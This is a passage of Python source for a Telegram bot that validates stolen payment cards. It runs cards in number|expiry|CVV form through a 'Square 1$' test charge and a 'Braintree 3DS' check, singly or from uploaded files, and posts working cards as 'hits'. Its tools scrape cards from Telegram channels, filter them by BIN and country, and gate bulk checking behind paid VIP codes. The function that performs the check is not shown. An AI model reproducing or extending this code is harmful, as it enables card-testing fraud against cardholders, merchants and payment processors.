            await reply_raw(message, premium_emoji(f"⏳ Wait {ANTI_SPAM_SECONDS}s.")); return
        last_check_time[uid] = now
    if not HAS_PLAYWRIGHT:
        await reply_raw(message, premium_emoji("❌ Playwright not installed on the server.")); return
    args = message.text.split()[1:]
    if not args:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/sq [card]</code>")); return
    card = " ".join(args)
    msg = await bot.reply_to(message, premium_emoji("🧪 Checking Square 1$...\n⏱ up to 3 minutes"))
    t0 = time.time()
    result = await check_with_rotation(card)
    taken = round(time.time() - t0, 2)
    un = message.from_user.username or message.from_user.first_name or "Unknown"
    us = get_user_status(uid)
    text = await format_square_response(card, result, taken, un, us, "Single")
    try: await bot.edit_message_text(text, chat_id=message.chat.id, message_id=msg.message_id)
    except Exception: pass
    if result.get("status") == "CHARGE":
        hit_counter += 1
        await send_hit(message.chat.id, hit_counter, un, "🔥 Charge $1", result.get("message", ""), "Square 1$")
    elif result.get("status") == "LIVE":
        hit_counter += 1
        await send_hit(message.chat.id, hit_counter, un, "💵 Live (Insufficient)", result.get("message", ""), "Square 1$")


@dp.message(Command("stop"))
async def stop(message: Message):
    if banned_guard(message): return
    stop_users[message.from_user.id] = True
    await reply_raw(message, premium_emoji("🛑 Stopping..."))


# ==================== Menus ====================
def _main_menu_rows():
    return [
        [{"text": "Gateways Auth", "callback_data": "auth_panel",
          "style": "success", "icon_custom_emoji_id": BUTTON_EMOJI["auth"]},
         {"text": "Gateways Charge", "callback_data": "check_panel",
          "style": "primary", "icon_custom_emoji_id": BUTTON_EMOJI["charge"]}],
        [{"text": "Plans", "callback_data": "vip_cmds",
          "style": "primary", "icon_custom_emoji_id": BUTTON_EMOJI["plans"]},
         {"text": "Tools", "callback_data": "tools_panel",
          "style": "primary", "icon_custom_emoji_id": BUTTON_EMOJI["tools"]}],
        [{"text": "My Account", "callback_data": "my_account",
          "style": "danger", "icon_custom_emoji_id": BUTTON_EMOJI["my_account"]}],
    ]


@dp.message(Command("start"))
async def start(message: Message):
    if banned_guard(message): return
    ALL_USERS.add(message.from_user.id)
    un = message.from_user.username or "No Username"
    text = premium_emoji(f"⚡ Welcome! @{un} ⚡\n- - - - - - - - - - - - - - - - - - - - - -\n🚀 Bot Status: Online")
    await send_raw(message.chat.id, text, rows=_main_menu_rows())


@dp.callback_query(F.data == "auth_panel")
async def auth_panel_cb(call: CallbackQuery):
    await answer_raw(call)
    text = premium_emoji(
        "🔐 <b>AUTH GATEWAYS</b>\n\n"
        "💳 <b>Braintree 3DS</b>\n"
        "Type: <code>/vbv [card]</code>\n\n"
        "Example:\n"
        "<code>/vbv 4111111111111111|12|25|123</code>"
    )
    rows = [
        [{"text": "Braintree 3DS", "callback_data": "braintree_info",
          "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}],
        [{"text": "Back", "callback_data": "back_start", "style": "danger"}],
    ]
    await safe_edit(call, text, rows)


@dp.callback_query(F.data == "braintree_info")
async def braintree_info_cb(call: CallbackQuery):
    await answer_raw(call)
    text = premium_emoji("💳 <b>Braintree 3DS</b>\n\nType:\n<code>/vbv [card]</code>\n\nExample:\n<code>/vbv 4111111111111111|12|25|123</code>")
    rows = [[{"text": "Back", "callback_data": "auth_panel", "style": "danger"}]]
    await safe_edit(call, text, rows)


@dp.callback_query(F.data == "tools_panel")
async def tools_panel_cb(call: CallbackQuery):
    await answer_raw(call)
    text = premium_emoji(
        "🔧 <b>TOOLS PANEL</b>\n\n"
        "🧹 <code>/clean</code> — Filter expired & duplicates\n"
        "📁 <code>/split [parts]</code> — Split file into parts\n"
        "🔍 <code>/bin [prefix]</code> — Search cards by prefix\n"
        "🌐 <code>/fl</code> — Extract cards by country\n"
        "🌐 <code>/fl US</code> — Filter directly by country\n"
        "📥 <code>/scr [link] [amount]</code> — Scrape from Telegram channel\n"
        "🛑 <code>/stop</code> — Stop current process\n"
        "🔑 <code>/code [key]</code> — Activate VIP code"
    )
    rows = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    await safe_edit(call, text, rows)


@dp.callback_query(F.data == "my_account")
async def my_account_cb(call: CallbackQuery):
    await answer_raw(call)
    un = call.from_user.username or "No Username"
    us = get_user_status(call.from_user.id)
    text = premium_emoji(f"👤 MY ACCOUNT:\n🆔 ID: <code>{call.from_user.id}</code>\n👤 Username: @{un}\n💎 Status: {us}")
    rows = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    await safe_edit(call, text, rows)


@dp.callback_query(F.data == "back_start")
async def back_start_cb(call: CallbackQuery):
    await answer_raw(call)
    un = call.from_user.username or "No Username"
    text = premium_emoji(f"⚡ Welcome! @{un} ⚡\n- - - - - - - - - - - - - - - -\n🚀 Bot Status: Online")
    await safe_edit(call, text, _main_menu_rows())


@dp.callback_query(F.data == "vip_cmds")
async def vip_cmds_cb(call: CallbackQuery):
    await answer_raw(call)
    text = premium_emoji("💎 PLANS:\n\n🚧 للاشتراك تواصل مع الأدمن.")
    rows = [[{"text": "Back", "callback_data": "back_start", "style": "danger"}]]
    await safe_edit(call, text, rows)


@dp.callback_query(F.data == "check_panel")
async def check_panel_cb(call: CallbackQuery):
    await answer_raw(call)
    text = premium_emoji("💳 Choose check type:")
    rows = [
        [{"text": "Square 1$", "callback_data": "check_square",
          "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}],
        [{"text": "Back", "callback_data": "back_start", "style": "danger"}],
    ]
    await safe_edit(call, text, rows)


@dp.callback_query(F.data == "check_square")
async def check_square_cb(call: CallbackQuery):
    await answer_raw(call)
    text = premium_emoji("🧪 To check a card, type:\n<code>/sq [card]</code>\n\nExample:\n<code>/sq 5405344138117744|05|2027|775</code>")
    rows = [[{"text": "Back", "callback_data": "check_panel", "style": "danger"}]]
    await safe_edit(call, text, rows)


@dp.callback_query(F.data.startswith("stop_mass_"))
async def stop_mass_callback(call: CallbackQuery):
    await answer_raw(call, "🛑 Stopping...")
    try:
        uid = int(call.data.split("_")[2])
        stop_users[uid] = True
    except Exception: pass


# ==================== File Upload & Gateway ====================
def can_user_check(uid, mode="file"):
    if uid in ADMINS: return True
    if is_banned(uid): return False
    if uid in VIP_USERS and VIP_USERS[uid] > time.time(): return True
    return mode == "single"


@dp.message(F.document)
async def handle_file_panel(message: Message):
    if banned_guard(message): return
    uid = message.from_user.id
    chat_id = message.chat.id
    ALL_USERS.add(uid)
    if not can_user_check(uid, "file"):
        await reply_raw(message, premium_emoji("❌ This feature is only for VIP subscribers.")); return
    try:
        fp = await _download_doc(message)
        with open(fp, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        count = 0
        for line in lines: count += len(extract_cards_from_text(line))
        if uid not in ADMINS and uid in VIP_USERS and VIP_USERS[uid] > time.time():
            if count > VIP_FILE_LIMIT:
                await reply_raw(message, premium_emoji(f"❌ Max {VIP_FILE_LIMIT} cards for VIP!\n📊 Your file: <code>{count}</code>"))
                try: os.remove(fp)
                except Exception: pass
                return
        pending_files[uid] = {"file_path": fp, "chat_id": chat_id, "ts": time.time()}
        rows = [
            [{"text": "Square 1$", "callback_data": "gateway_square",
              "style": "success", "icon_custom_emoji_id": PREMIUM_EMOJI_IDS["BOT"]}],
        ]
        await reply_raw(message, premium_emoji(f"📁 File Received!\n💳 Cards: <code>{count}</code>\n\nChoose gateway:"), rows=rows)
    except Exception as e:
        await reply_raw(message, premium_emoji(f"❌ Error: {e}"))


@dp.callback_query(F.data.startswith("gateway_"))
async def gateway_callback(call: CallbackQuery):
    await answer_raw(call)
    uid = call.from_user.id
    gtype = call.data.split("_")[1] if "_" in call.data else ""
    if uid not in pending_files:
        try: await bot.edit_message_text(premium_emoji("❌ File expired."), chat_id=call.message.chat.id, message_id=call.message.message_id)
        except Exception: pass
        return
    if not can_user_check(uid, "file"):
        try: await bot.edit_message_text(premium_emoji("❌ This feature is only for VIP subscribers."), chat_id=call.message.chat.id, message_id=call.message.message_id)
        except Exception: pass
        return
    un = call.from_user.username or call.from_user.first_name or "Unknown"
    fp = pending_files[uid]["file_path"]
    chat_id = pending_files[uid]["chat_id"]
    try: await bot.edit_message_text(premium_emoji(f"✅ {gtype.upper()} selected! Processing..."), chat_id=call.message.chat.id, message_id=call.message.message_id)
    except Exception: pass
    gm = {"square": "Square 1$"}
    gname = gm.get(gtype, "Unknown")
    try:
        if gtype == "square":
            await process_square_file(fp, chat_id, gname, un)
    except Exception as e:
        try: await bot.send_message(chat_id, premium_emoji(f"❌ Processing error: {e}"))
        except Exception: pass
    pending_files.pop(uid, None)


# ==================== Admin ====================
def _is_admin(msg): return msg.from_user.id in ADMINS


@dp.message(Command("set_session"))
async def set_session_cmd(message: Message):
    if not _is_admin(message): return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/set_session [string]</code>")); return
    s = parts[1].strip()
    try: StringSession(s)
    except Exception as e:
        await reply_raw(message, premium_emoji(f"❌ Invalid session: {e}")); return
    msg = await bot.reply_to(message, premium_emoji("🔄 Saving and reconnecting..."))
    try:
        ok = await reload_telethon(s)
        if ok: await bot.edit_message_text(premium_emoji("✅ Session saved. Telethon is now live."), chat_id=message.chat.id, message_id=msg.message_id)
        else: await bot.edit_message_text(premium_emoji("⚠️ Session saved but Telethon failed to connect."), chat_id=message.chat.id, message_id=msg.message_id)
    except Exception as e:
        await bot.edit_message_text(premium_emoji(f"❌ Error: {e}"), chat_id=message.chat.id, message_id=msg.message_id)


@dp.message(Command("set_square"))
async def set_square_cmd(message: Message):
    if not _is_admin(message): return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/set_square [url]</code>")); return
    url = parts[1].strip()
    if not url.startswith("http"):
        await reply_raw(message, premium_emoji("❌ Must be a URL.")); return
    _save_square_url(url)
    await reply_raw(message, premium_emoji(f"✅ Square URL saved:\n<code>{url}</code>"))


@dp.message(Command("show_square"))
async def show_square_cmd(message: Message):
    if not _is_admin(message): return
    url = _load_square_url()
    await reply_raw(message, premium_emoji(f"🧪 Current Square URL:\n<code>{url}</code>"))


@dp.message(Command("ban_user"))
async def ban_user(message: Message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/ban_user [id or @username]</code>")); return
    target, err = await resolve_target_user(message, args[0])
    if not target:
        await reply_raw(message, premium_emoji(f"❌ Could not resolve user: {err}")); return
    if target == message.from_user.id:
        await reply_raw(message, premium_emoji("❌ You cannot ban yourself.")); return
    add_ban(target)
    await reply_raw(message, premium_emoji(f"✅ User <code>{target}</code> banned."))
    try:
        await bot.send_message(target, BAN_REPLY_TEXT)
    except Exception:
        pass


@dp.message(Command("unban_user"))
async def unban_user(message: Message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/unban_user [id or @username]</code>")); return
    target, err = await resolve_target_user(message, args[0])
    if not target:
        await reply_raw(message, premium_emoji(f"❌ Could not resolve user: {err}")); return
    if not is_banned(target):
        await reply_raw(message, premium_emoji("❌ This user is not banned.")); return
    remove_ban(target)
    await reply_raw(message, premium_emoji(f"✅ User <code>{target}</code> unbanned."))
    try:
        await bot.send_message(target, premium_emoji("✅ You have been unbanned."))
    except Exception:
        pass


@dp.message(Command("addpm", "addprm"))
async def add_pm(message: Message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if len(args) < 2:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/addpm [id or @username] [days]</code>")); return
    target, err = await resolve_target_user(message, args[0])
    if not target:
        await reply_raw(message, premium_emoji(f"❌ Could not resolve user: {err}")); return
    try:
        days = int(args[1])
        if days <= 0: raise ValueError
    except Exception:
        await reply_raw(message, premium_emoji("❌ Invalid number of days.")); return
    VIP_USERS[target] = int(time.time()) + days * 86400
    expiry_dt = datetime.fromtimestamp(VIP_USERS[target]).strftime("%Y-%m-%d %H:%M")
    await reply_raw(message, premium_emoji(f"✅ تم إضافة خطط الاشتراك للمستخدم\n🆔 <code>{target}</code>\n⏱ <code>{days}</code> days\n📅 Expires: <code>{expiry_dt}</code>"))


@dp.message(Command("rmpm", "rmprm", "rmadd"))
async def remove_pm(message: Message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if not args:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/rmpm [id or @username]</code>")); return
    target, err = await resolve_target_user(message, args[0])
    if not target:
        await reply_raw(message, premium_emoji(f"❌ Could not resolve user: {err}")); return
    VIP_USERS.pop(target, None)
    await reply_raw(message, premium_emoji(f"✅ تم ازالة خطط اشتراك من المستخدم\n🆔 <code>{target}</code>"))


@dp.message(Command("wafa"))
async def wafa_command(message: Message):
    if not _is_admin(message): return
    args = message.text.split()[1:]
    if len(args) < 2:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/wafa [days] [max_users]</code>")); return
    try:
        duration, max_users = int(args[0]), int(args[1])
        code = "WAFA-" + "-".join("".join(random.choices(string.ascii_uppercase + string.digits, k=4)) for _ in range(3))
        CODES[code] = {"duration": duration, "max_users": max_users, "used": 0, "used_by": [], "created": time.time()}
        await reply_raw(message, premium_emoji(f"💰 Code: <code>{code}</code>\n⏱ Duration: <code>{duration}</code> days\n👥 Max users: <code>{max_users}</code>"))
    except Exception:
        await reply_raw(message, premium_emoji("❌ Invalid arguments."))


@dp.message(Command("code"))
async def code_command(message: Message):
    if banned_guard(message): return
    args = message.text.split()[1:]
    if not args:
        await reply_raw(message, premium_emoji("💡 Usage: <code>/code [key]</code>")); return
    code = args[0].upper()
    uid = message.from_user.id
    if code not in CODES:
        await reply_raw(message, premium_emoji("❌ Invalid code.")); return
    cd = CODES[code]
    if uid in cd.get("used_by", []):
        await reply_raw(message, premium_emoji("❌ You already redeemed this code.")); return
    if cd["used"] >= cd["max_users"]:
        await reply_raw(message, premium_emoji("❌ This code has reached its maximum uses.")); return
    if uid in VIP_USERS and VIP_USERS[uid] > time.time():
        await reply_raw(message, premium_emoji("❌ You already have an active VIP subscription.")); return
    duration = cd["duration"]
    expiry_ts = int(time.time()) + duration * 86400
    VIP_USERS[uid] = expiry_ts
    cd["used"] += 1
    cd.setdefault("used_by", []).append(uid)
    expiry_dt = datetime.fromtimestamp(expiry_ts).strftime("%Y-%m-%d %H:%M")
    await reply_raw(message, premium_emoji(
        f"✅ Code redeemed successfully\n"
        f"💎 VIP is now active\n"
        f"📅 Expires: <code>{expiry_dt}</code>"
    ))


# ==================== Cleanup ====================
async def cleanup_task():
    while True:
        await asyncio.sleep(300)
        now = time.time()
        for uid, e in list(pending_files.items()):
            if now - e.get("ts", 0) > 1800:
                try: os.remove(e["file_path"])
                except Exception: pass
                pending_files.pop(uid, None)
        for k, e in list(FL_STORAGE.items()):
            try:
                ts = int(k.split("_")[1])
                if now - ts > 3600:
                    try: os.remove(e["fp"])
                    except Exception: pass
                    FL_STORAGE.pop(k, None)
            except Exception: pass


# ==================== Main ====================
async def main():
    await init_telethon()
    asyncio.create_task(cleanup_task())
    print("🚀 Bot Started!")
    await dp.start_polling(bot)


if __name__ == "__main__":
    asyncio.run(main())
